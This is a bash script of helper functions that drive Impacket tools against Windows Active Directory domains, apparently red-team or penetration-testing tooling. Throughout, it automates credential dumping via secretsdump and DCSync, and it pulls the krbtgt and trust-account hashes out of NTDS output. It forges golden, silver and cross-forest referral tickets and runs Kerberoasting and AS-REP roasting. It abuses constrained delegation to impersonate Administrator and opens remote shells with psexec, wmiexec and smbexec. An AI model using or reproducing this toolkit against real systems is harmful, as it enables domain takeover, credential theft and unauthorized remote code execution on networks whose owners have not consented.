#!/bin/bash

run_impacket() {
    local impacket_command="$1"
    if [[ -z "$impacket_command" ]]; then
        echo "Impacket command must be specified."
        return 1
    fi
    local impacket_command_options=""
    if [[ ! -z "$2" ]]; then
        impacket_command_options="$2"
        echo "impacket_command_options=$impacket_command_options"
    fi
    local proxychain_command=""
    if [[ -z "$hash_file" ]]; then
        hash_file="hashes"
    fi
    if [[ -z "$username" ]] ; then
        echo "WARNING Username was not set. Ensure that you are sure about this"    
    fi
    if [[ -z "$domain" ]] ; then
        echo "No domain was set. Make sure you are sure about this"
    fi
    if [[ -z "$target_ip" ]]; then
        echo "target_ip is not set" 
    fi
    if [[ ! -z "$use_proxychain" ]] && [[ "$use_proxychain" == "true" ]]; then
        proxychain_command="proxychains -q "
        echo "Running $impacket_command with proxychains"
    else
        proxychain_command=""
    fi
    if [[ ! -z "$dc_host" ]]; then
        impacket_command_options="$impacket_command_options -dc-host $dc_host"
    fi
    if [[ ! -z "$dc_ip" ]]; then
        impacket_command_options="$impacket_command_options -dc-ip $dc_ip"
    fi
    if [[ -z "$dc_host" ]] && [[ -z "$dc_ip" ]]; then
        echo "No DC host or IP specified. Make sure this is your intention." 
    fi
    local target=""
    if [[ -z "$KRB5CCNAME" ]] || [[ -z "$target_ip" ]]; then
        target="'$username'"
    fi
    if [[ ! -z "$password" ]] && [[ -z "$ntlm_hash" ]] && [[ -z "$KRB5CCNAME" ]]; then
        target="$target:'$password'"
    fi
    if [[ ! -z "$domain" ]]; then
        if [[ ! -z "$target" ]]; then
            target="$domain/$target"
        fi
    fi
    if [[ ! -z "$target_ip" ]]; then
        target="$target@$target_ip"        
    fi
    if [[ ! -z "$impacket_additional_options" ]] && [[ "$impacket_additional_options" == *"-just-dc"* ]]; then        
        target=""
    fi
    if [[ ! -z "$output_hashes" ]] && [[ "$output_hashes" == "true" ]]; then
        impacket_command_options="$impacket_command_options -outputfile $hash_file"
        if [[ -f "$hash_file" ]]; then
            echo "$hash_file already exists, skipping impacket"
            return 0
        elif [[ -f "$hash_file.secrets" ]]; then
            echo "$hash_file.secrets already exists, skipping impacket"
            return 0
        fi
    fi
    local hashes_option="" 
    local kerberos_option=""
    local precommand_statements=""
    if [[ ! -z "$KRB5CCNAME" ]]; then
        if [[ -f "$KRB5CCNAME" ]]; then
            echo "Using Kerberos ticket cache: $KRB5CCNAME"
            kerberos_option="-k"
            local KRB5CCNAME_LOCAL=$(echo "$KRB5CCNAME" | sed 's/\\/\\\\/g' | sed 's/\$/\\$/g')
            precommand_statements="KRB5CCNAME=$KRB5CCNAME_LOCAL "
        fi    
    elif [[ ! -z "$ntlm_hash" ]]; then
        if [[ $ntlm_hash == *":"* ]]; then
            hashes_option="-hashes $ntlm_hash"
        else
            hashes_option="-hashes :$ntlm_hash"
        fi
        kerberos_option=""
        password=""
    fi
    impacket_command_options="$impacket_command_options $hashes_option $kerberos_option"
    echo "going to set cmd options"
    local run_cmd_option=""    
    if [[ ! -z "$run_cmd" ]] && [[ "$run_cmd" == "true" ]]; then
        echo "Preparing to run command: $cmd"
        if [[ -z "$cmd" ]]; then
            echo "Command must be set when run_cmd is true."
        fi
        if [[ "$cmd" == *powershell* ]]; then
            run_cmd_option="$cmd"
        else
            run_cmd_option=$(encode_powershell "$cmd")
        fi
        run_cmd_option=$(echo "$run_cmd_option" | sed 's/"/\\"/g')
    fi
    local impacket_additional_options_local
    if [[ -z $impacket_additional_options ]]; then
        echo "No additional options set for impacket."
    else
        echo "impacket_additional_options=$impacket_additional_options"
        impacket_additional_options_local="$impacket_additional_options"
    fi
    echo "target=$target"
    local command_string="${precommand_statements}${proxychain_command}$impacket_command $impacket_command_options $impacket_additional_options_local -no-pass $target"
    echo $command_string \"$run_cmd_option\"
    if [[ ! -z "$impacket_generate_command" ]] && [[ "$impacket_generate_command" == "true" ]]; then
        echo "Generated command: $command_string \"$run_cmd_option\""
        out_cmd="$command_string"
    elif [[ -z $run_cmd_option ]]; then
        echo "Running command: $command_string"
        eval $command_string | tee -a $trail_log
    else
        echo "Running command: $command_string \"$run_cmd_option\""
        eval $command_string \"$run_cmd_option\"  | tee -a $trail_log
    fi
}

run_impacket_secretsdump () {

    if [[ -z "$hash_file" ]]; then
        if [[ -z $target_ip ]]; then
            hash_file="hashes.secretsdump"
        else
            hash_file="hashes.secretsdump.$target_ip"
        fi
    elif [[ "$hash_file" == *"$target_ip"* ]]; then
        echo "Using existing hash file for target IP: $hash_file"
    else
        echo "Hash file for target IP does not match existing hash file: $hash_file"
        hash_file="hashes.secretsdump.$target_ip"
        echo "Updated hash file to: $hash_file"
    fi
    local secretsdump_additional_options=""
    if [[ -z "$target_username" ]]; then
        echo "Target username was not set. Assuming just-dc-user was not needed"
    else
        secretsdump_additional_options="-just-dc-user $target_username"
    fi
    local output_hashes="true"
    run_impacket "secretsdump.py" "$secretsdump_additional_options"

}

run_impacket_dcsync() {
    
    if [[ -z "$target_ip" ]]; then
        echo "Target ip must be set before running dcsync."
        return 1
    fi  
    hash_file="hashes.dcsync.$target_ip"
    if [[ -f "$hash_file.secrets" ]]; then
        echo "$hash_file already exists, skipping dcsync"
        return 0
    fi
    run_impacket_secretsdump

}

run_impacket_golden_ticket() {

    if [[ -z "$aes_key" ]]; then
        echo "AES key must be set before running golden ticket."
        return 1
    fi
    if [[ -z $domain_sid ]]; then
        echo "Domain SID must be set before running golden ticket."
        return 1
    fi
    if [[ -z $domain ]]; then
        echo "Domain must be set before running golden ticket."
        return 1
    fi
    if [[ -z $ticket_username ]]; then
        echo "Ticket username must be set before running golden ticket."
        return 1
    fi
    if [[ -z $ticket_uid ]]; then
        echo "Ticket UID must be set before running golden ticket."
        return 1
    fi
    local additional_options=""
    if [[ ! -z "$extra_sid" ]]; then
        echo "Using extra SID: $extra_sid"
        additional_options="$additional_options -extra-sid $extra_sid"
    fi
    echo ticketer.py -aesKey $aes_key -domain-sid $domain_sid -domain $domain -user-id $ticket_uid $additional_options "$ticket_username"
    ticketer.py -aesKey $aes_key -domain-sid $domain_sid -domain $domain -user-id $ticket_uid $additional_options "$ticket_username"

}

run_impacket_wmiexec() {
    if [[ -z "$username" ]] || [[ -z "$target_ip" ]]; then
        echo "Username, NTLM hash, and target IP address must be set before running Impacket WMICExec command."
        return 1
    fi
    if pgrep -f "wmiexec.py .*$target_ip"; then
        echo "Impacket WMIExec is already running, please stop it first."
        return 0
    fi
    local wmiexec_shell_type_option
    if [[ ! -z "$wmiexec_shell_type" ]]; then
        wmiexec_shell_type_option="-shell-type $wmiexec_shell_type"
    else
        wmiexec_shell_type_option="-shell-type powershell"
    fi
    output_hashes="false"
    run_impacket "impacket-wmiexec $wmiexec_shell_type_option" "$1"
}

run_impacket_psexec() {

    if [[ -z "$username" ]] || [[ -z "$target_ip" ]]; then
        echo "Username, NTLM hash, and target IP address must be set before running Impacket PsExec command."
        return 1
    fi
    if pgrep -f "psexec.py .*$target_ip"; then
        echo "Impacket PsExec is already running, please stop it first."
        return 0
    fi
    run_impacket "impacket-psexec" "$1"
}

run_impacket_smbexec() {
    if [[ -z "$username" ]] || [[ -z "$target_ip" ]]; then
        echo "Username, NTLM hash, and target IP address must be set before running Impacket SMBExec command."
        return 1
    fi
    if pgrep -f "smbexec.py .*$username.*$target_ip"; then
        echo "Impacket SMBExec is already running, please stop it first."
        return 0
    fi
    local smbexec_shell_type_option
    if [[ ! -z "$smbexec_shell_type" ]]; then
        smbexec_shell_type_option="-shell-type $smbexec_shell_type"
    else
        smbexec_shell_type_option="-shell-type powershell"
    fi
    run_impacket "impacket-smbexec $smbexec_shell_type_option" "$1"
}

run_impacket_mssqlclient() {
    if [[ -z "$target_ip" ]]; then
        echo "Target IP address must be set before running Impacket mssqlclient command."
        return 1
    fi
    if [[ ! -z $sql_cmd ]];then    
        local escaped_cmd=$(echo "$sql_cmd" | sed -E "s/\"/'/g")
        if [[ $sql_cmd == *"RECONFIGURE"* ]]; then
            echo "$escaped_cmd" > query.sql
            impacket_additional_options+=" -file query.sql"
        else
            escaped_cmd="BEGIN TRANSACTION; $escaped_cmd; COMMIT;"
            echo "$escaped_cmd" > query.sql
            impacket_additional_options+=" -file query.sql"    
        fi
    elif pgrep -f "mssqlclient.py .*$target_ip"; then
        if [[ ! -z $username ]]; then
            echo "Checking if Impacket MSSQLClient is already running for user $username on target $target_ip..."
            local test_string=${username%\$}
            if pgrep -f "mssqlclient.py.*$test_string.*$target_ip"; then
                echo "Impacket MSSQLClient is already running for user $username, please stop it first."
                return 0                
            fi
        else
            echo "Impacket MSSQLClient is already running for target $target_ip, please stop it first."
            return 0
        fi
    fi
    run_impacket "impacket-mssqlclient" "$1"
}

run_impacket_asrep_roasting() {
    if [[ -z "$hash_file" ]]; then
        hash_file="hashes.asreproast"
    fi
    local output_hashes="true"
    run_impacket "impacket-GetNPUsers" "-request $1"
}

run_impacket_kerberoast_forest() {
    if [[ -z "$target_domain" ]]; then
        echo "Target domain must be set before running Impacket Kerberoast for forest."
        return 1
    fi
    local impacket_additional_options="-target-domain $target_domain"
    run_impacket_kerberoast "$1"
}

run_impacket_kerberoast() {
    if [[ -z "$hash_file" ]]; then
        if [[ -z $domain ]]; then
            hash_file="hashes.kerberoast"
        else
            hash_file="hashes.kerberoast.$domain"
        fi
    fi    
    if [[ -z $dc_ip ]]; then
        echo "Warning, DC IP is not set"
    fi
    local target_ip=
    local output_hashes="true"
    run_impacket "impacket-GetUserSPNs" "-request $1"
}

run_impacket_getspns() {
    echo "Running Impacket GetUserSPNs..."
    local hash_file
    local target_ip
    run_impacket "impacket-GetUserSPNs"
}

run_impacket_lookupsid() {
    echo "Running Impacket LookUpSID..."
    hash_file=""
    if [[ -z $username ]]; then
        echo "Username must be set before running LookUpSID."
        return 1
    fi    
    run_impacket "lookupsid.py"
}

run_impacket_silverticket() {
    echo "Running Impacket SilverTicket..."
    if [[ ! -z $spn ]]; then
        # Support the old method of setting spn
        echo "Using spn variable, please change to target_spn instead."
        target_spn="$spn"
    fi
    if [[ -z $target_spn ]]; then
        target_spn="host/$domain"
        echo "SPN not set, using default: $target_spn"
    fi
    local ticket_additional_option="-spn $target_spn"
    run_impacket_ticketer
}

run_impacket_ticketer() {

    if [[ -z $target_username ]]; then
        echo "Ticket target_username must be set before running ticketer."
        return 1
    fi
    echo "Ensure that your target_ip points to the domain controller"
    run_impacket_lookupsid | tee lookupsid_$target_ip.txt
    local domain_information=$(cat lookupsid_$target_ip.txt)
    local domain_sid=$(echo "$domain_information" | grep "Domain SID" | awk -F': ' '{print $2}' )
    if [[ -z $domain_sid ]]; then
        echo "Failed to extract Domain SID from LookUpSID output."
        return 1
    fi
    echo "Domain SID: $domain_sid"
    if [[ -z $target_user_sid ]]; then
        local target_user_sid=$(echo "$domain_information" | grep "$target_username" | awk -F ':' '{print $1}')   
        if [[ -z $target_user_sid ]]; then
            echo "Failed to extract User SID for $target_username from LookUpSID output."
            return 1
        fi
    fi
    echo "User SID: $target_user_sid"
    local ticket_hash_option=""
    if [[ -z $ntlm_hash ]] && [[ -z $aes_key ]]; then
        if [[ ! -z $password ]]; then
            if [[ -z $ticket_key_option ]] || [[ $ticket_key_option == "rc4" ]]; then
                ntlm_hash=$(generate_ntlm_hash "$password")
            elif [[ $ticket_key_option == "aes" ]]; then
                aes_key=$(generate_aes_kerberos_key "$password" | grep "AES256" | awk -F': ' '{print $2}')
            else
                echo "Unsupported key option: $ticket_key_option"
                return 1
            fi
        fi
    fi    
    if [[ ! -z $ntlm_hash ]]; then
        ticket_hash_option+="-nthash $ntlm_hash "
        target_nthash=$ntlm_hash
    fi
    if [[ ! -z $aes_key ]]; then
        ticket_hash_option+="-aesKey $aes_key "
    fi
    local ticket_authentication_option=""
    #if [[ ! -z $username ]] && [[ ! -z $password ]]; then
    #    ticket_authentication_option+="-request -user $username -password '$password' "
    #fi
    # Netbios domain name, so remove the domain suffix if present
    if [[ $domain == *"."* ]]; then
        domain=$(echo "$domain" | awk -F'.' '{print $1}')
    fi
    if [[ -f "$target_username.ccache" ]]; then
        rm "$target_username.ccache"
    fi
    local ticket_additional_option_local=$ticket_additional_option
    if [[ ! -z $target_groups ]]; then  
        ticket_additional_option_local+=" -groups $target_groups"
    fi
    local ticketer_command="ticketer.py -domain-sid $domain_sid -user-id $target_user_sid -domain $domain $ticket_hash_option $ticket_authentication_option $ticket_additional_option_local \"$target_username\""
    echo $ticketer_command
    eval $ticketer_command
    if [[ -f "$target_username.ccache" ]]; then
        echo "Ticket successfully created: $target_username.ccache"
        KRB5CCNAME="$target_username.ccache"
        if [[ ! -z $target_nthash ]]; then
            impacket-describeTicket $KRB5CCNAME --rc4 $target_nthash
        elif [[ ! -z $aes_key ]]; then
            impacket-describeTicket $KRB5CCNAME --aes $aes_key
        fi
        target_ip=$(echo "$target_spn" | awk -F'/' '{print $2}')
    fi

}

run_impacket_getadusers() {
    if [[ -z "$username" ]] || [[ -z "$target_ip" ]]; then
        echo "Username and target IP address must be set before running Impacket GetADUsers command."
        return 1
    fi
    local clear=false
    if [[ -z $impacket_additional_options ]]; then
        clear=true
        impacket_additional_options="-all"
    fi    
    run_impacket "impacket-GetADUsers" "$1"
    if [[ "$clear" == "true" ]]; then
        impacket_additional_options=""
    fi
}

run_impacket_getuserspns() {
    if [[ -z "$username" ]] || [[ -z "$target_ip" ]]; then
        echo "Username and target IP address must be set before running Impacket GetUserSPNs command."
        return 1
    fi
    run_impacket "impacket-GetUserSPNs" "$1"
}

get_domain_sid() {
    local target_dc=$1
    if [[ -z $target_dc ]]; then
        echo "Target DC is not specified."
        return 1
    fi
    local target_username=$2
    if [[ ! -z $target_username ]]; then
        local username="$target_username"
    fi
    local target_password="$3"
    if [[ ! -z $target_password ]]; then
        local password="$target_password"
    fi
    
    if [[ -z $domain ]]; then
        echo "Domain is not specified."
        return 1
    fi
    if [[ -z $username ]]; then
        echo "Username not specified."
        return 1
    fi
    if [[ -z $password ]] && [[ -z $ntlm_hash ]]; then
        echo "Password or NTLM hash must be specified."
        return 1
    fi
    target_ip="$target_dc"
    output_sid=$(run_impacket_lookupsid | grep -i "Domain SID is" | awk '{print $NF}')
    echo "Output SID = $output_sid"
    echo $output_sid
}

perform_golden_ticket() {
    target_nthash_type="golden"
    perform_generic_ticket
}

#uses inter realm key
perform_referral_ticket() {
    target_nthash_type="referral"
    perform_generic_ticket
}

perform_generic_ticket () {
    local target_username_local="$target_username"
    target_username=""
    if [[ -z $target_nthash_type ]]; then
        target_nthash_type="golden"
    fi
    if [[ -z $target_nthash ]]; then
        echo "Target NT hash is not specified for type $target_nthash_type"
        echo "Attempting to find the target NT hash from available sources."
        target_ip="$domain_fqdn"
        run_impacket_secretsdump
        local ntds_file="$hash_file.ntds"
        if [[ ! -f "$ntds_file" ]]; then
            echo "Failed to find NTDS file."
            return 1
        fi
        if [[ $target_nthash_type == "referral" ]]; then
            local inter_realm_computername="${target_domain_fqdn%%.*}"
            inter_realm_computername="${inter_realm_computername^^}"
            echo "inter_realm_computername = $inter_realm_computername"
            echo "ntds_file = $ntds_file"
            grep "$inter_realm_computername\\\$" "$ntds_file"
            target_nthash=$(grep "$inter_realm_computername\\\$" "$ntds_file" | awk -F':' '{print $4}')
            echo "target_nthash = $target_nthash"
        elif [[ $target_nthash_type == "golden" ]]; then
            echo "ntds_file = $ntds_file"
            grep "krbtgt" "$ntds_file"
            target_nthash=$(grep "krbtgt" "$ntds_file" | awk -F':' '{print $4}')
            echo "target_nthash = $target_nthash"
        fi
    fi
    if [[ -z $target_nthash ]]; then
        echo "Failed to obtain target NT hash."
        return 1
    fi

    if [[ -z $target_username_local ]]; then
        target_username_local="admin-$RANDOM"
        echo "Target username is not specified. Using random username: $target_username_local"

    fi
    if [[ -z $target_rid ]]; then
        target_rid=519
    fi        
    if [[ -z $target_domain_sid ]]; then
        get_domain_sid "$target_domain_fqdn" "$target_domain_username" "$target_domain_password"
        target_domain_sid=$output_sid
    fi
    if [[ -z $target_domain_sid ]]; then
        echo "Failed to obtain target domain SID."
        return 1
    fi
    echo "Target domain SID = $target_domain_sid"
    get_domain_sid "$domain_fqdn"
    domain_sid=$output_sid
    if [[ -z $domain_sid ]]; then
        echo "Failed to obtain domain SID."
        return 1
    fi
    echo "Domain SID = $domain_sid"
    local spn_option=""
    if [[ $target_nthash_type == "referral" ]]; then
        spn_option="-spn \"krbtgt/$target_domain_fqdn\""
    fi
    local command="ticketer.py -nthash $target_nthash -domain-sid $domain_sid -domain $domain_fqdn -extra-sid \"$target_domain_sid-$target_rid\" $spn_option \"$target_username_local\""
    echo "$command"
    eval "$command"
    if [[ $target_nthash_type == "referral" ]]; then
        admin_ccache=$(KRB5CCNAME="$target_username_local.ccache" getST.py -no-pass -debug -spn "CIFS/$target_dc" "$target_domain_fqdn/$target_username_local@$target_domain_fqdn" | grep "Saving ticket" | awk '{print $NF}')
        if [[ -z $admin_ccache ]]; then
            echo "Failed to obtain admin ccache."
            return 1
        fi
    elif [[ $target_nthash_type == "golden" ]]; then
        admin_ccache=$target_username_local.ccache
        echo "Admin ccache = $admin_ccache"
    fi
    KRB5CCNAME="$admin_ccache"
    impacket-describeTicket $KRB5CCNAME --rc4 $target_nthash
    username="$target_username_local"
    domain=$target_domain_fqdn
    target_ip=$target_dc
    if [[ $target_dc != *"."* ]]; then
        target_ip="$target_dc.$target_domain_fqdn"
    fi
    run_impacket_psexec ""


}

run_impacket_getTGT() {
    echo "Running getTGT"
    if [[ -z $domain_fqdn ]]; then
        echo "Domain FQDN must be set for getTGT."
        return 1
    fi
    local domain=$domain_fqdn
    if [[ -z $username ]]; then
        echo "Username must be set for getTGT."
        return 1
    fi
    run_impacket "impacket-getTGT"
    if [[ -f "$username.ccache" ]]; then
        echo "TGT ccache obtained: $username.ccache"
        KRB5CCNAME="$username.ccache"
    else
        echo "Failed to obtain TGT ccache."
        return 1
    fi
}

run_impacket_getST() {
    if [[ -z $domain_fqdn ]]; then
        echo "Domain FQDN must be set for getST."
        return 1
    fi
    if [[ -z $target_spn ]]; then
        echo "Target SPN must be set for getST."
        return 1
    fi
    if [[ -z $target_impersonate_username ]]; then
        target_impersonate_username="Administrator"
        echo "Target impersonate username not set for getST. Defaulting to Administrator."
    fi
    if [[ -z $ntlm_hash ]]; then
        if [[ ! -z $password ]]; then
            local ntlm_hash=$(generate_ntlm_hash "$password")
        fi
    fi        
    local domain="$domain_fqdn"
    target_ip=""
    local getst_logfile="getst.$domain_fqdn.log"
    run_impacket "impacket-getST" "-spn $target_spn -impersonate $target_impersonate_username" | tee "$getst_logfile"
    local st_ccache=$(cat "$getst_logfile" | grep -oP "Saving ticket in \K.*")
    if [[ -f "$st_ccache" ]]; then
        echo "ST ccache obtained: $st_ccache"
        KRB5CCNAME="$st_ccache"
    else
        echo "Failed to obtain ST ccache."
        return 1
    fi
    target_ip=$(echo "$target_spn" | cut -d'/' -f2 )
    echo "target_ip = $target_ip"

}

run_impacket_constrained_delegation() {
    local target_ip=
    if [[ -z $kcd_username ]]; then
        echo "kcd_username is not set."
        return 1
    fi
    if [[ -z $kcd_password ]] && [[ -z $kcd_ntlm_hash ]]; then
        echo "kcd_password and kcd_ntlm_hash are not set."
        return 1
    fi
    local username=$kcd_username
    local password=$kcd_password
    local ntlm_hash=$kcd_ntlm_hash
    run_impacket_getTGT
    run_impacket_getST    
}


perform_allowedToDelegate() {
    echo "Performing allowed to delegate check"
    if [[ ! -z $domain_fqdn ]]; then
        if [[ -z $domain ]]; then
            local domain="$domain_fqdn"
        fi
    fi
    if [[ -z $target_ip ]]; then
        if [[ ! -z $domain_fqdn ]]; then
            target_ip=$domain_fqdn
        elif [[ ! -z $domain ]]; then
            target_ip=$domain        
        else
            echo "Failed to determine target IP."
            return 1        
        fi
    fi
    echo "Target IP: $target_ip"
    if [[ -z $secretsdump_file ]]; then
        echo "Secretsdump file must be provided."
        return 1
    fi
    if [[ -z $controlled_machine ]]; then
        echo "Controlled machine must be provided."
        return 1
    fi 
    local username="${controlled_machine%\$}\$"
    echo "Using username: $username"
    local test_user="${username%\$}"
    local ntlm_hash=$(cat "$secretsdump_file" | grep "$test_user" | tail -n 1 | awk -F ':' '{print $3}')
    echo "NTLM hash for $test_user: $ntlm_hash"
    local command="findDelegation.py -hashes :$ntlm_hash '$domain/$username'  -user '$username'"
    echo "Running command: $command"
    eval "$command"
    local username="${controlled_machine%\$}\$"
    local impacket_additional_options
    if [[ $target_spn != *"cifs" ]] ; then
        impacket_additional_options="-altservice 'cifs'"
    fi
    run_impacket_getST
        
}